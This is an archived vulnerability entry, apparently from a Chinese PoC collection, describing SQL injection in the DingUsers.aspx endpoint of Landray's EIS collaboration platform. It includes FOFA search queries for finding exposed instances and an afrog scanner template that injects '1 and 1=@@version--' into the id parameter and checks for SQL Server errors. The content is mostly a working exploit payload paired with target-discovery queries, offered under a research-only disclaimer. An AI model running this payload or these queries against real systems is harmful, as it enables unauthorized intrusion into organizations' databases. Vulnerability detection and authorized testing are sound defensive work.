---
title: 'landray-zhihuixietong-dingusers-sqli: 蓝凌EIS智慧协同平台DingUsers.aspx接口存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-zhihuixietong-dingusers-sqli.yaml
biupoc_url: https://poc.biu.life/ti/avvh9v7jRMSE6MH3AXgTAuRMTwEHHgnN0fLb8qiMAMvfSF3JTJqsuqxDWYf_9S-oK5Pg5i7eshNS-Mc_IO58Iw0hluOlXtI1tuHnHzjO68tBR0cgt9x75W6pgjemgwCTqFyorWptLA2BO7BCke92a8AZGbzX_BmMCeggrLDLy_wFL3s
references:
- https://cn-sec.com/archives/4323467.html
- https://www.ddpoc.com/DVB-2025-9672.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/landray/landray-eis-dingusers-sqli.yaml
- https://cn-sec.com/archives/2544293.html
- https://www.ddpoc.com/DVB-2024-8622.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# landray-zhihuixietong-dingusers-sqli: 蓝凌EIS智慧协同平台DingUsers.aspx接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/avvh9v7jRMSE6MH3AXgTAuRMTwEHHgnN0fLb8qiMAMvfSF3JTJqsuqxDWYf_9S-oK5Pg5i7eshNS-Mc_IO58Iw0hluOlXtI1tuHnHzjO68tBR0cgt9x75W6pgjemgwCTqFyorWptLA2BO7BCke92a8AZGbzX_BmMCeggrLDLy_wFL3s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

蓝凌智慧协同平台eis集合了非常丰富的模块，满足组织企业在知识、协同、项目管理系统建设等需求。蓝凌EIS智慧协同平台DingUsers.aspx接口存在SQL注入漏洞fofa: body="/sc ripts/jquery.landray.common.js" || body="v11_QRcodeBar clr" || title="智慧协同平台"&& body="欢迎登录智慧协同平台"

## PoC

```yaml
id: landray-zhihuixietong-dingusers-sqli

info:
  name: 蓝凌EIS智慧协同平台DingUsers.aspx接口存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    蓝凌智慧协同平台eis集合了非常丰富的模块，满足组织企业在知识、协同、项目管理系统建设等需求。蓝凌EIS智慧协同平台DingUsers.aspx接口存在SQL注入漏洞
    fofa: body="/sc ripts/jquery.landray.common.js" || body="v11_QRcodeBar clr" || title="智慧协同平台"&& body="欢迎登录智慧协同平台"
  reference:
    - https://cn-sec.com/archives/4323467.html
  tags: landray,sqli
  created: 2024/09/03

rules:
  r0:
    request:
      method: GET
      path: /SM/DingUsers.aspx?id=1%20and%201=@@version--
    expression: response.status == 500 && "Microsoft SQL Server".bmatches(response.body)

expression: r0()
```

独立文件：[`pocs/2025/2025_landray-zhihuixietong-dingusers-sqli-蓝凌eis智慧协同平台dingusers-aspx接口存在sql注入漏洞.yaml`](../../pocs/2025/2025_landray-zhihuixietong-dingusers-sqli-蓝凌eis智慧协同平台dingusers-aspx接口存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-zhihuixietong-dingusers-sqli.yaml
- https://cn-sec.com/archives/4323467.html
- https://www.ddpoc.com/DVB-2025-9672.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/landray/landray-eis-dingusers-sqli.yaml
- https://cn-sec.com/archives/2544293.html
- https://www.ddpoc.com/DVB-2024-8622.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
